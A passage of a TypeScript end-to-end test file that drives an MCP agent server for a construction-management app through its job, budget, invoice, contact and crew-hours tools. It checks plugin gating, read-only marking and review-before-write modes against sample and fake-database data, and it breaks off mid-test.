import './document-numbering.test';
import { isDeepStrictEqual } from 'node:util';
import { documentBody } from '../src/documents/render';
import { budgetDocument } from '../src/core/documents/budget';
import { applySample, emptyCrew } from '../src/plugins/crew/sample';
import { workspaceAction } from '../agent/connections';
import { domainRow, storageChanges } from '../src/link-storage';
// Tests the agent server end to end on the sample data: a real MCP client connects over HTTP
// (in-process), lists the tools, and runs every tool.
// Run with `npm run test:agent` (bundled by scripts/agent-test.mjs).
import { Client, StreamableHTTPClientTransport } from '@modelcontextprotocol/client';
import { InMemoryServerEventBus, type ServerEventBus } from '@modelcontextprotocol/server';
import type { Db, PluginChoices, StoredFile } from '../src/data';
import { ALL_LISTS, NOTABLE, readyDb, seed } from '../src/seed';
import { aboutId, deleteNote, editNote, liveLinks, notesAbout, putAbout, putNote, rollUp, whyNotAbout, whyNotDecide, whyNotNote, type NoteInput } from '../src/core/notes/notes';
import type { RecordRef } from '../src/core/notes/types';
import { activeOf, normalizeChoices } from '../src/plugins/activation';
import { PLUGIN_BASES } from '../src/plugins/bases';
import type { PluginBase } from '../src/plugins/sdk';
import type { BidsDb } from '../src/plugins/bids/types';
import { existsSync, readFileSync, readdirSync } from 'node:fs';
import { agentContext, eventsFor, mcpHandlerFor, protectedResourceMetadata, type AskPdf } from '../src/agent/http';
import { handlePdfRequest } from '../src/documents/server/http';
import { packZip } from '../src/documents/kit/zip';
import type { AgentContext } from '../src/agent/sdk';
import { adminOnly, AdminOnlyRefused, DatabaseNeedsUpdate, diffRecords, missingJobRows, writeChanges, type AnyDb, type Changes } from '../src/records';
import { describeChange, recordChanges } from '../src/core/history/describe';
import { describedAs } from '../src/core/history/described';
import { changeToUndo, notUndone, planUndo, readChange, undoDescription, whyNotUndoBy, type ChangeToUndo, type UndoActor } from '../src/core/history/undo';
import { CORE_AREAS } from '../src/core/areas';
import { fieldChanges, groupChanges, madeBy } from '../src/core/history/changes';
import { CLI_MARKER, viaOf, whoOf, type ResolvedEntry } from '../src/core/history/source';
import { lastChanges } from '../src/core/history/query';
import type { RecordChange } from '../src/core/history/types';
import type { Activity } from '../src/data';
import { FakeSupabase } from './fake-supabase';
import { signedInAccount } from '../src/session';
import { isOn } from '../src/plugins/registry';
import { runTool, toolsFor as offeredTools } from '../src/agent/server';
import { defineTool } from '../src/agent/sdk';
import { z } from 'zod';
import { todayYmd } from '../src/model';
import { buildJob, putJob, setJobCustomer, whyNotJobName } from '../src/jobs';
import { buildAccount, buildPerson, putAccount, putPerson } from '../src/contacts';
import { billableBudgets, createInvoice, editInvoice, invoiceLabel, invoiceMoney, invoicePayments, nextInvoiceNumber, recordPayment, setInvoiceStatus, whyNotCreateInvoice, whyNotInvoiceStatus, whyNotPayInvoice } from '../src/core/money-in/invoices';
import { billMoney, canMoveBill, createBill, editBill, recordBillPayment, setBillStatus, whyNotMoveBill } from '../src/core/money-out/bills';
import { approveBudget, budgetLabel, jobRollup, openAlternates, whyNotBudgetStatus } from '../src/core/money-in/budgets';
import { awardBid, whyNotAward, whyNotRecordBid } from '../src/plugins/bids/bids';

let failures = 0;
const check = (ok: unknown, what: string) => {
  console.log(`${ok ? '✓' : '✗'} ${what}`);
  if (!ok) failures++;
};

/**
 * A connected client for a company whose data is `store.db`. With `cloud`, the company's data is
 * in a fake Supabase `records` table and every request loads and saves it exactly as the agent
 * server does (agentContext, src/records.ts); `store.db` then reads the table back. Without, saves
 * go straight back into `store.db`.
 */
type Store = { crew?: ReturnType<typeof emptyCrew>; db: Db; rpcs?: { fn: string; args?: Record<string, unknown> }[]; cloud?: FakeSupabase };
type ConnectOptions = { user?: AgentContext['user']; ask?: AskPdf; modern?: boolean; elicit?: 'accept' | 'decline'; asked?: string[]; bus?: ServerEventBus; onToolsChanged?: (names: string[]) => void };

const USER = { email: 'dana@example.com', name: 'Dana Cole' };
const fakeRpc = (store: Store) => (fn: string, args?: Record<string, unknown>) => {
  if (fn === 'files_access') return 'off';
  (store.rpcs ??= []).push({ fn, args });
  if (fn === 'permissions_state') return { revision: 'current', enabled: false, actions: [], roles: [], members: [], jobs: [{id:'oak',name:'Oak Street'}], audit: ['private'], proposals: ['unrelated'] };
  if (fn === 'propose_permissions') {
    if (args?.revision !== 'current') throw new Error('Stale revision');
    return 'pending';
  }
  if (fn === 'crew') {
    const command = args?.p_command as Parameters<typeof applySample>[1];
    return store.crew = applySample(store.crew ?? emptyCrew(), command);
  }
  const team = [{ user_id: 'u-dana', email: 'dana@example.com', role: 'owner', since: '2026-11-01', pending: false, expires_at: null }, { user_id: null, email: 'new@example.com', role: 'member', since: '2026-11-20', pending: true, expires_at: '2026-11-27' }];
  return fn === 'company_team' ? team : fn === 'history_clients' ? [{ client_id: 'claude', name: 'Claude', uri: 'https://claude.ai' }, { client_id: 'cli-laptop', name: 'BuildTrack CLI · laptop', uri: CLI_MARKER }] : fn === 'invite_member' ? '2026-12-04T00:00:00Z' : null;
};

/** The company's rows read back into a Db, written independently of src/records.ts so it checks it. */
function snapshot(fake: FakeSupabase, companyId: string): Db {
  const out: Record<string, unknown> = {};
  const rows = fake.of(companyId).sort((a, b) => a.sort - b.sort || (a.id < b.id ? -1 : a.id > b.id ? 1 : 0));
  for (const k of (rows.find((r) => r.collection === '$schema')?.data as string[] | undefined) ?? []) out[k] = [];
  for (const r of rows.map(domainRow)) {
    if (r.collection === '$meta') out[r.id] = r.data;
    else if (r.collection !== '$schema') ((out[r.collection] ??= []) as unknown[]).push(r.data);
  }
  return out as unknown as Db;
}

/** A store whose data lives in a fake Supabase, uploaded the way the app uploads a new company's data. */
async function cloudStore(db: Db): Promise<Store> {
  const store: Store = { db } as Store;
  const fake = new FakeSupabase((fn, args) => fakeRpc(store)(fn, args));
  await writeChanges(fake.client, 'c1', storageChanges(diffRecords({}, db as unknown as AnyDb, new Map(), 'test'), {...db}), { id: 'upload', description: "Uploaded the company's data" });
  Object.defineProperty(store, 'db', { get: () => snapshot(fake, 'c1'), set: () => { throw new Error('change a cloud store through tools'); } });
  store.cloud = fake;
  return store;
}

async function connect(store: Store, o: ConnectOptions = {}) {
  const ctx = async (): Promise<AgentContext> => {
    if (store.cloud) return agentContext(store.cloud.client, { id: 'c1', name: store.db.companyName }, o.user ?? USER, o.ask);
    const noPdf = async () => { throw new Error('No PDF server in this test.'); };
    const callPdf = o.ask ?? noPdf;
    return {
      db: store.db,
      plugins: activeOf(PLUGIN_BASES, normalizeChoices(store.db.plugins)),
      company: { id: 'c1', name: store.db.companyName },
      user: o.user ?? USER,
      save: async (next) => void (store.db = next),
      rpc: async <T,>(fn: string, args?: Record<string, unknown>) => fakeRpc(store)(fn, args) as T,
      history: async () => [], // history is the database's
      hasPdf: !!o.ask,
      pdf: async (req, opts) => (await callPdf('document' in req ? { ...req } : { document: req, ...(opts?.layout ? { layout: opts.layout } : {}) })) as never,
      templates: callPdf,
    };
  };
  // a fresh server for every request, as on Vercel
  const fetch = async (url: string | URL, init?: RequestInit) => mcpHandlerFor(await ctx(), o.bus).fetch(new Request(url, init));
  const client = new Client(
    { name: 'test', version: '1.0.0' },
    {
      ...(o.modern ? { versionNegotiation: { mode: 'auto' as const } } : {}),
      ...(o.elicit ? { capabilities: { elicitation: { form: {} } } } : {}),
      ...(o.onToolsChanged ? { listChanged: { tools: { onChanged: (_e: unknown, tools: { name: string }[] | null) => o.onToolsChanged!((tools ?? []).map((t) => t.name)) } } } : {}),
    },
  );
  if (o.elicit) {
    client.setRequestHandler('elicitation/create', async (req) => {
      o.asked?.push(String((req.params as { message?: string }).message));
      return o.elicit === 'accept' ? { action: 'accept', content: { confirm: true } } : { action: 'decline' };
    });
  }
  await client.connect(new StreamableHTTPClientTransport(new URL('http://localhost/mcp'), { fetch }));
  return client;
}

const text = (r: { content?: unknown }) => ((r.content as { text: string }[])[0]?.text ?? '');
/** Every tool call that went ahead (no error, nothing left to confirm), in order. */
const wentAhead: string[] = [];
const call = async (client: Client, name: string, args: Record<string, unknown> = {}) => {
  const r = await client.callTool({ name, arguments: args });
  const out = { error: r.isError ? text(r) : '', data: r.isError ? null : JSON.parse(text(r)) };
  if (!out.error && !out.data?.needsConfirmation && out.data?.changed !== false) wentAhead.push(name);
  return out;
};

// The app and the server know the same plugins.
// The app and the server know the same plugins (index.ts imports each folder, bases.ts each folder's base.ts).
const folders = (file: string, re: RegExp) => [...readFileSync(file, 'utf8').matchAll(re)].map((m) => m[1]).filter((f) => f !== 'sdk').sort().join();
check(folders('src/plugins/index.ts', /from '\.\/(\w+)'/g) === folders('src/plugins/bases.ts', /from '\.\/(\w+)\/base'/g), 'src/plugins/index.ts and bases.ts list the same plugins');
// …and every plugin with a tools.ts has its tools listed in src/agent/plugins.ts
const withTools = readdirSync('src/plugins').filter((f) => existsSync(`src/plugins/${f}/tools.ts`)).sort().join();
check(withTools === folders('src/agent/plugins.ts', /from '\.\.\/plugins\/(\w+)\/tools'/g), 'src/agent/plugins.ts lists every plugin folder with a tools.ts');

const sample = seed();
// the signed-in person is a team member, so activity says who did what
const store: Store = { db: { ...sample, team: sample.team.map((t, i) => (i === 0 ? { ...t, email: 'dana@example.com' } : t)) } };
const client = await connect(store);
const tools = (await client.listTools()).tools;
const names = tools.map((t) => t.name);
console.log(`  tools: ${names.join(', ')}`);
for (const n of ['company_overview', 'operations_pulse', 'list_records', 'get_record', 'search_records', 'job_budgets', 'job_billing', 'open_invoices', 'bills_owed', 'bid_comparison', 'job_costs', 'document_data']) check(names.includes(n), `offers ${n}`);
check(tools.find((t) => t.name === 'job_costs')?.annotations?.readOnlyHint === true, 'read tools are marked read-only');
check(tools.find((t) => t.name === 'operations_pulse')?.annotations?.readOnlyHint === true, 'operations_pulse is marked read-only');
check(tools.find((t) => t.name === 'create_job')?.annotations?.readOnlyHint === false, 'write tools are not marked read-only');

const overview = await call(client, 'company_overview');
check(overview.data?.company === 'Acme Design Build Co.', 'company_overview names the company');
// Relationships and templates use dedicated tools. Preferences and backups stay outside generic reads.
const specialized = ['links', 'documentBundles', 'bundleFiles', 'preferences', 'backupCheckpoints'];
const missingReads = ALL_LISTS.filter((key) => !(key in overview.data.records));
check(JSON.stringify(missingReads.sort()) === JSON.stringify(specialized.sort()), 'all ordinary record collections available to agents, exceptions: ' + missingReads.join(', '));
check(tools.find((t) => t.name === 'get_budget')?.annotations?.readOnlyHint === true &&
  tools.find((t) => t.name === 'update_budget')?.annotations?.readOnlyHint === false, 'budget reads are automatic and edits require review');
const job = store.db.jobs.find((j) => store.db.budgets.some((b) => b.jobId === j.id && b.status === 'Approved'))!;

const pulse = await call(client, 'operations_pulse');
check(
  !pulse.error &&
    typeof pulse.data?.today === 'string' &&
    Array.isArray(pulse.data?.needsAction) &&
    Array.isArray(pulse.data?.waitingOnOthers) &&
    Array.isArray(pulse.data?.byJob) &&
    pulse.data.summary?.totalActions === pulse.data.needsAction.length &&
    pulse.data.activePlugins.includes('buildtrack.invoices') &&
    pulse.data.activePlugins.includes('buildtrack.procurement'),
  'operations_pulse returns structured cross-plugin brief with active plugins',
);
const jobPulse = await call(client, 'operations_pulse', { jobId: job.id });
check(
  !jobPulse.error &&
    jobPulse.data.byJob.length === 1 &&
    jobPulse.data.byJob[0].jobId === job.id &&
    jobPulse.data.needsAction.every((i: { jobId?: string }) => i.jobId === job.id),
  'operations_pulse filters cleanly by jobId',
);
const minePulse = await call(client, 'operations_pulse', { mineOnly: true });
check(
  !minePulse.error &&
    minePulse.data.needsAction.every((i: { assignedToMe: boolean }) => i.assignedToMe) &&
    minePulse.data.waitingOnOthers.every((i: { assignedToMe: boolean }) => i.assignedToMe),
  'operations_pulse mineOnly filters to the acting user',
);
check((await call(client, 'operations_pulse', { jobId: 'nope' })).error.includes('No job'), 'operations_pulse refuses an unknown jobId');

const costs = await call(client, 'job_costs', { jobId: job.id });
check(costs.data?.costCodes?.length > 0 && typeof costs.data.totals.projectedProfit === 'number', `job_costs works out ${job.name}`);
const budgets = await call(client, 'job_budgets', { jobId: job.id });
check(budgets.data?.contract.price > 0, 'job_budgets has a contract price');
const billing = await call(client, 'job_billing', { jobId: job.id });
check(billing.data?.contract === Math.round(budgets.data.contract.price * 100) / 100, 'job_billing contract matches the approved budgets');
const docData = await call(client, 'document_data', { jobId: job.id });
check(docData.data?.mergeFields.job.name === job.name && docData.data.sources.some((s: { id: string; hasData: boolean; fields: object }) => s.id === 'contract_summary' && s.hasData && s.fields), 'document_data lists the merge fields and the sources for a job');
const usdFormat = (n: number) => '$' + n.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });
const summary = await call(client, 'document_data', { jobId: job.id, source: 'contract_summary' });
check(summary.data?.data.total === usdFormat(budgets.data.contract.price), `document_data's contract summary total is job_budgets' contract (${summary.data?.data.total})`);
const proposalOf = store.db.budgets.find((b) => b.jobId === job.id && b.kind === 'Proposal')!;
const scope = await call(client, 'document_data', { jobId: job.id, document: `proposal ${proposalOf.number}`, source: 'scope_by_area' });
check(scope.data?.document === `Proposal ${proposalOf.number}` && scope.data.data.areas.length > 0 && !JSON.stringify(scope.data.data).includes('$'), 'document_data reads a proposal\'s scope by area, by its name, with no amounts');
check((await call(client, 'document_data', { jobId: job.id, source: 'scope_by_area' })).error.includes('Needs a proposal'), 'a source that needs a document says so');
check((await call(client, 'document_data', { jobId: job.id, document: 'Invoice 999-9' })).error.includes('Its documents:'), 'an unknown document lists the job\'s documents');
check(Array.isArray((await call(client, 'open_invoices')).data?.invoices), 'open_invoices lists invoices');
check(typeof (await call(client, 'bills_owed')).data?.totals.owed === 'number', 'bills_owed totals what is owed');
const pkg = store.db.bidPackages[0];
const bids = await call(client, 'bid_comparison', { packageId: pkg.id });
check(bids.data?.bids.length === store.db.bids.filter((b) => b.packageId === pkg.id).length, 'bid_comparison lists every bid on the package');
check((await call(client, 'job_costs', { jobId: 'nope' })).error.includes('No job'), 'a wrong id comes back as a readable error');
const listed = await call(client, 'list_records', { collection: 'budgets', where: { jobId: job.id }, limit: 2 });
check(listed.data?.records.length <= 2 && listed.data.total >= listed.data.records.length, 'list_records filters and pages');
check((await call(client, 'get_record', { collection: 'jobs', id: job.id })).data?.name === job.name, 'get_record reads a record');
check((await call(client, 'search_records', { text: job.name.split(' ')[0] })).data?.results.length > 0, 'search_records finds the job');
check((await call(client, 'list_records', { collection: 'preferences' })).error !== '', "list_records won't read lists no plugin owns");

// Turning a plugin off takes its tools and records away on the next request
store.db = { ...store.db, plugins: { off: ['buildtrack.procurement'], roles: {} } as PluginChoices };
const after = await connect(store);
const afterNames = (await after.listTools()).tools.map((t) => t.name);
check(!afterNames.includes('list_selections') && afterNames.includes('bills_owed'), 'Procurement off: list_selections is gone, the rest stay');
check((await call(after, 'list_records', { collection: 'selections' })).error !== '', 'Procurement off: its records are hidden');
const noProcPulse = await call(await connect(store), 'operations_pulse');
check(
  !noProcPulse.error &&
    !noProcPulse.data.activePlugins.includes('buildtrack.procurement') &&
    !noProcPulse.data.needsAction.some((i: { category: string }) => i.category === 'procurement_risk'),
  'Procurement off: operations_pulse omits procurement items',
);
store.db = { ...store.db, plugins: { off: ['buildtrack.schedule'], roles: {} } };
const noSchedule = await call(await connect(store), 'document_data', { jobId: job.id });
check(noSchedule.data && !noSchedule.data.sources.some((s: { id: string }) => s.id === 'schedule_milestones'), 'Schedule off: document_data no longer offers schedule_milestones');
store.db = { ...store.db, plugins: { off: ['buildtrack.budgets'], roles: {} } };
const legacyClient = await connect(store);
const legacyTools = (await legacyClient.listTools()).tools.map((t) => t.name);
check(legacyTools.includes('job_billing'), 'legacy budget choices retain invoice tools');
const legacyPulse = await call(legacyClient, 'operations_pulse');
check(['buildtrack.budgets', 'buildtrack.invoices'].every(id => legacyPulse.data.activePlugins.includes(id)), 'legacy budget choices retain financial reminders');

// ── Changing data ──────────────────────────────────────────────────────────────────────────
{
  // loaded from and saved to a (fake) database, as the agent server does
  const st = await cloudStore({ ...store.db, plugins: undefined });
  const fake = st.cloud!;
  const c = await connect(st); // no confirmation forms: the agent has to ask in the conversation
  const firstCall = wentAhead.length;
  const writing = new Set((await c.listTools()).tools.filter((t) => !t.annotations?.readOnlyHint).map((t) => t.name));
  const job = st.db.jobs.find((j) => j.status === 'In Progress') ?? st.db.jobs[0];
  const code = st.db.costCodes[0].id;
  const from = {collection:"jobs",id:job.id};
  const to = {collection:"costCodes",id:code};
  check((await call(c,"link_records",{from,to,reason:"Verify linking"})).data?.changed,"link two visible records");
  check((await call(c,"related_records",{record:to})).data?.records[0]?.id===job.id,"read the backlink from storage");
  check((await call(c,"link_records",{from:to,to:from,remove:true,reason:"Remove test link"})).data?.changed,"unlink in reverse");

  // jobs, contacts, tasks
  const acct = await call(c, 'create_account', {
    name: 'Brightwater Glass',
    types: ['Subcontractor'],
    trade: 'Glass',
    licenseNumber: 'CA-1099112',
    preferredPaymentMethod: 'ACH',
    taxIdType: 'EIN',
    taxId: '94-0007788',
    bankRoutingNumber: '121000358',
    bankAccountNumber: '0001234567',
    w9OnFile: true,
    insuranceExpiry: '2027-08-31',
  });
  check(acct.data?.id && st.db.accounts.some((a) => a.name === 'Brightwater Glass'), 'create_account adds an account');
  check(
    acct.data?.licenseNumber === 'CA-1099112' &&
      acct.data?.preferredPaymentMethod === 'ACH' &&
      acct.data?.taxIdType === 'EIN' &&
      acct.data?.taxId === '94-0007788' &&
      acct.data?.w9OnFile === true &&
      acct.data?.insuranceExpiry === '2027-08-31',
    'create_account stores vendor payment & compliance fields',
  );
  const updatedAcct = await call(c, 'update_account', {
    id: acct.data.id,
    preferredPaymentMethod: 'Wire',
    insuranceExpiry: '',
  });
  check(
    updatedAcct.data?.preferredPaymentMethod === 'Wire' &&
      updatedAcct.data?.licenseNumber === 'CA-1099112' &&
      updatedAcct.data?.taxId === '94-0007788' &&
      updatedAcct.data?.w9OnFile === true &&
      !('insuranceExpiry' in (updatedAcct.data ?? {})),
    'update_account updates and clears compliance fields while preserving untouched ones',
  );
  check((await call(c, 'create_account', { name: 'brightwater glass', types: ['Vendor'] })).error.includes('already'), 'create_account refuses a duplicate');
  const person = await call(c, 'create_person', { firstName: 'Rita', lastName: 'Moss', accountId: acct.data.id, title: 'Estimator' });
  check(st.db.memberships.some((m) => m.personId === person.data?.id && m.accountId === acct.data.id), 'create_person joins them to the account');
  check((await call(c, 'update_person', { personId: person.data.id, phone: '555-0100' })).data?.phone === '555-0100', 'edit a contact');
  const phase = await call(c, 'save_schedule_entry', { jobId: job.id, name: 'Work', start: '2027-01-01', end: '2027-01-03' });
  const scheduleRef = { jobId: job.id, entryId: phase.data.id };
  check((await call(c, 'save_schedule_entry', { ...scheduleRef, progress: 45 })).data?.progress === 45, 'edit schedule');
  check((await call(c, 'save_schedule_entry', { ...scheduleRef, dependsOn: [scheduleRef.entryId] })).error.includes('cyclic'), 'reject cycles');
  const teamSize = st.db.team.length;
  const hire = await call(c, 'create_person', { firstName: 'Verify', lastName: 'Crew', isEmployee: true });
  check(hire.data?.isEmployee === true, 'create_person can mark an employee');
  check(!person.data?.isEmployee, 'ordinary contacts default to unmarked');
  const originalFetch = globalThis.fetch;
  try {
    globalThis.fetch = async (input, init) => {
      const req = new Request(input, init);
      if (req.headers.get('authorization') !== 'Bearer synthetic' || req.headers.get('x-buildtrack-company') !== 'c1') throw Error();
      return mcpHandlerFor(await agentContext(st.cloud!.client, {id:'c1',name:st.db.companyName}, USER)).fetch(req);
    };
    let reviews = 0;
    const action = async (tool: string, args: Record<string, unknown>, approve = false, mode: 'ask'|'automatic'|'read-only' = 'ask') => {
      const result = JSON.parse(await workspaceAction('https://example.test', 'employee',
        async () => ({company:'c1',email:USER.email,token:'synthetic'}),
        {source:'buildtrack',conversation:'crew-test',tool,params:JSON.stringify(args)},
        async () => { reviews++; return approve; }, true, mode));
      if (result.declined || result.readOnly) return result;
      if (tool === 'report_crew_hours') check(result.reviewCard === 'approved', 'Agent sees card approval separately from time submission');
      if (tool === 'crew_board') check(!result.reviewCard, 'board reads do not claim approval');
      if (result.error || !result.content?.[0]?.text) throw Error('Tool failed: ' + tool);
      return JSON.parse(result.content[0].text);
    };
    const site = await call(c, 'create_job', {name:'Maple Site',address:'10 Maple Ct'});
    const pair = {jobId:site.data.id,currentName:'Maple Site',address:'10 Maple Ct',renameTo:'Maple Annex',newJobName:'Maple House',newJobStatus:'Estimating',customers:[{id:person.data.id,name:'Rita Moss'},{id:hire.data.id,name:'Verify Crew'}]};
    const beforeJobs = st.db.jobs;
    check((await action('rename_and_create_job', pair, true, 'read-only')).readOnly && reviews === 0, 'read only blocks both changes before review');
    check((await action('rename_and_create_job', pair, false, 'ask')).declined && isDeepStrictEqual(st.db.jobs,beforeJobs), 'declining the combined review changes neither job');
    check(!!(await call(c,'rename_and_create_job',{...pair,newJobName:pair.renameTo})).error &&
      isDeepStrictEqual(st.db.jobs,beforeJobs), 'invalid new name leaves the existing job alone');
    check(!!(await call(c,'rename_and_create_job',{...pair,customers:[{id:person.data.id,name:'Old Name'}]})).error &&
      isDeepStrictEqual(st.db.jobs,beforeJobs), 'stale customer details prevent both changes');
    reviews = 0;
    const pairResult = await action('rename_and_create_job', pair, false, 'automatic');
    check(reviews === 0 && st.db.jobs.find(j=>j.id===pair.jobId)?.name === pair.renameTo &&
      st.db.jobs.some(j=>j.id===pairResult.created.id && j.address===pair.address && j.status==='Estimating' && j.name===pair.newJobName) &&
      pair.customers.every(customer => st.db.jobLinks.some(l=>l.jobId===pairResult.created.id && l.partyId===customer.id && l.role==='Customer')), 'Automatic saves both jobs with both customers without review');
    check(!!(await call(c,'rename_and_create_job',{...pair,newJobName:'Maple Extra'})).error && !st.db.jobs.some(j=>j.name==='Maple Extra'), 'stale combined review cannot create another job');
    const extra = await action('create_job', {name:'Oak Site',status:'Estimating'}, false, 'automatic');
    check(extra.id && reviews === 0, 'Automatic creates an estimate without review');
    const oak = {jobId:extra.id};
    const cleared = await action('update_job', {...oak,end:''}, false, 'automatic');
    const renamed = await action('update_job', {...oak,name:'Oak House'}, false, 'automatic');
    check(cleared.end === '' && renamed.name === 'Oak House' && renamed.end === '' && reviews === 0, 'Automatic clears and preserves blank end dates through rename');
    for (const patch of [{closed:true},{closed:false},{status:'Completed'},{name:'Other',closed:true}]) {
      check((await action('update_job', {...oak,...patch}, false, 'automatic')).declined, 'job transitions still require review');
    }
    reviews = 0;
    const reviewed = await action('rename_and_create_job', {...pair,currentName:pair.renameTo,renameTo:'Maple West',newJobName:'Maple East'}, true, 'ask');
    check(reviews === 1 && reviewed.created.name === 'Maple East', 'Ask first reviews the combined change once');
    const setup = { name: 'Birch Cottage', newOwners: [
      {firstName:'Lee', lastName:'Park', email:'lee@example.test'},
      {firstName:'Sam', lastName:'Park', phone:'555-0102'},
    ] };
    const missing = missingJobRows({jobs:[{id:'old'},{id:'live'},{id:'new'}], people:[{id:'local'},{id:'owner'}],jobLinks:[{id:'link'}]},
      new Map(), {jobs:[{id:'old'}]}, {jobs:[{id:'live'}]}, {people:[{id:'local'}]});
    check(missing.map(row => row.id).join() === 'owner,new,link', 'job catch-up skips deletes, realtime arrivals and local edits');
    const beforeSetup = st.db.people.length;
    reviews = 0;
    check((await action('create_job_with_owners', setup, true, 'read-only')).readOnly && !reviews, 'read only blocks job setup');
    check((await action('create_job_with_owners', setup, false, 'automatic')).declined && st.db.people.length === beforeSetup &&
      !st.db.jobs.some(j => j.name === setup.name), 'declining setup leaves no records');
    reviews = 0;
    const cottage = await action('create_job_with_owners', setup, true, 'automatic');
    check(reviews === 1 && st.db.people.length === beforeSetup + 2 &&
      st.db.jobLinks.filter(l => l.jobId === cottage.id && l.role === 'Customer').length === 2, 'one approval creates both owners and links them');
    check(!!(await call(c,'create_job_with_owners',{...setup,name:'Birch Two',existingOwners:[{id:person.data.id,name:'Stale'}]})).error &&
      !st.db.jobs.some(j => j.name === 'Birch Two'), 'stale owner blocks setup');
    const proposalId = st.db.budgets.find((b) => b.status === 'Draft' && st.db.budgetLines.some((l) => l.budgetId === b.id))!.id;
    const original = await action('get_budget', { budgetId: proposalId });
    const patch = { budgetId: proposalId, expectedUpdated: original.budget.updated, notes: 'Terms', lines: [{ id: original.lines[0].id, description: 'Scope\n• Work' }] };
    check((await action('update_budget', patch)).declined, 'panel waits for approval to edit a draft');
    await action('update_budget', patch, true);
    const saved = await action('get_budget', { budgetId: proposalId });
    check(saved.budget.notes === patch.notes && saved.lines[0].description === patch.lines[0].description && saved.totals.price === original.totals.price, 'panel reads back approved edits without changing price');
    const roster = await action('read_crew', {section:'entries'});
    check((roster as {total:number}).total === 0 && st.rpcs?.at(-1)?.args?.p_company === 'c1', 'Crew reads use the signed-in company');
    const time = await action('report_crew_hours', {revision:0,rows:[{personId:hire.data.id,day:'2025-02-03',jobId:'',site:'Shop',minutes:450}]},true,'automatic');
    check(time.entries?.length===1 && time.entries[0].status==='submitted' && time.entries[0].minutes===450, 'hosted Agent reports unscheduled time for review');
    const board = await action('crew_board',{start:'2025-02-03',end:'2025-02-09',personId:hire.data.id});
    check(board.workedMinutes===450 && board.rows[0].id===time.entries[0].id && !('rates' in board),'Crew board filters reported time without pay');
    const preview = await action('crew_payroll_preview',{start:'2025-02-03',end:'2025-02-09'});
    check(preview.issues===1 && preview.readyGrossCents===0 && preview.rows[0].issue==='Needs approval','Payroll preview excludes unapproved hours');
    const correction = {revision:board.revision,entryId:board.rows[0].id,correctionReason:'Shift ended early',action:'edit',changes:{minutes:360}};
    check((await action('correct_crew_hours',correction)).declined && st.crew?.revision===board.revision,'declining a correction leaves submitted hours untouched');
    check((await action('correct_crew_hours',correction,true,'read-only')).readOnly,'Read-only mode blocks Crew corrections');
    check((await call(c,'correct_crew_hours',{...correction,revision:0,confirmed:true})).error && st.crew?.revision===board.revision,'Stale correction leaves the report submitted');
    check((await call(c,'correct_crew_hours',{...correction,changes:{start:1400},confirmed:true})).error && st.crew?.revision===board.revision,'Invalid overnight edits cannot reopen submitted time');
    check((await action('crew_members',{})).total===0,'Crew grants exclude owners and pending invitations');
    const edited = await action('correct_crew_hours',correction,true);
    check(edited.entry.minutes===360 && edited.entry.status==='submitted' && edited.entry.site==='Shop','Agent resubmits the correction and preserves the site');
    const removed = await action('correct_crew_hours',{revision:edited.revision,entryId:edited.entry.id,correctionReason:'Duplicate report',action:'delete'},true);
    check(removed.entry.status==='cancelled','Agent cancels a submitted report with history');
    const plan = await action('update_crew',{revision:removed.revision,requestId:crypto.randomUUID(),command:{type:'save',planned:true,source:'Schedule',rows:[{personId:hire.data.id,day:'2025-02-03',jobId:'',site:'Shop',minutes:480}]}},true);
    const copy = await action('crew_copy_preview',{start:'2025-02-10',personIds:[hire.data.id]});
    check(copy.rows.length===1 && copy.rows[0].day==='2025-02-10' && copy.revision===plan.revision,'Copy preview only includes plans and does not write');
    const change = {revision:plan.revision,requestId:crypto.randomUUID(),command:{type:'rate',rate:{personId:person.data.id,day:'2026-12-01',cents:2500}}};
    const before = st.rpcs?.length;
    const proposal = await action('update_crew', change);
    check(proposal.declined && st.rpcs?.length === before, 'Crew pay changes wait for confirmation before writing');
    await action('update_crew', change, true);
    check((st.rpcs?.at(-1)?.args?.p_command as {requestId:string})?.requestId === change.requestId, 'Crew sends confirmed change to the versioned RPC');
    const found = await action('search_records', {collection:'people',text:'Rita Moss'});
    check(JSON.stringify(found).includes(person.data.id), 'hosted Agent finds the existing person without a job link');
    await action('set_person_employee', {personId:person.data.id,isEmployee:true}, true);
    const verified = await action('get_record', {collection:'people',id:person.data.id});
    check((verified as {isEmployee:boolean}).isEmployee, 'hosted Agent verifies employee status through the company MCP endpoint');
  } finally {
    globalThis.fetch = originalFetch;
  }
  const employees = await call(c, 'list_records', { collection: 'people', where: { isEmployee: true } });
  check(employees.data.records.some((p: { id: string }) => p.id === person.data.id), 'existing employees are filterable');
  await call(c, 'set_person_employee', { personId: person.data.id, isEmployee: false });
  check(st.db.people.find(p => p.id === person.data.id)?.isEmployee === false &&
    st.db.memberships.some(m => m.personId === person.data.id && m.accountId === acct.data.id && m.title === 'Estimator') &&
    st.db.team.length === teamSize, 'employee designation preserves affiliations and does not grant access');
  check((await call(c, 'set_person_employee', { personId: 'missing', isEmployee: true })).error, 'employee designation requires a known person');

  const newJob = await call(c, 'create_job', { name: 'Pine Street ADU', customerId: person.data.id });
  check(st.db.jobLinks.some((l) => l.jobId === newJob.data?.id && l.role === 'Customer'), 'create_job links the customer');
  check(!(await call(c, 'update_job', { jobId: newJob.data.id, status: 'Estimating' })).error && st.db.jobs.find((j) => j.id === newJob.data.id)?.status === 'Estimating', 'update_job changes the status');
  const closedRes = await call(c, 'update_job', { jobId: newJob.data.id, closed: true, closedReason: 'Client went with another GC' });
  const closedOverview = await call(c, 'company_overview');
  const closedOverviewJob = (closedOverview.data?.jobs as Array<{ id: string; status: string; closed: boolean; closedAt?: string; closedReason?: string }> | undefined)?.find((j) => j.id === newJob.data.id);
  check(
    !closedRes.error &&
      closedRes.data?.closed === true &&
      closedRes.data?.status === 'Estimating' &&
      closedRes.data?.closedAt === todayYmd() &&
      closedRes.data?.closedReason === 'Client went with another GC' &&
      closedOverviewJob?.closed === true &&
      closedOverviewJob?.closedAt === todayYmd() &&
      closedOverviewJob?.closedReason === 'Client went with another GC',
    'update_job closes a job without changing status and company_overview reports closed metadata',
  );
  const reopenedRes = await call(c, 'update_job', { jobId: newJob.data.id, closed: false });
  const reopenedOverview = await call(c, 'company_overview');
  const reopenedOverviewJob = (reopenedOverview.data?.jobs as Array<{ id: string; closed: boolean; closedAt?: string; closedReason?: string }> | undefined)?.find((j) => j.id === newJob.data.id);
  check(
    !reopenedRes.error &&
      !reopenedRes.data?.closed &&
      !('closedAt' in (reopenedRes.data ?? {})) &&
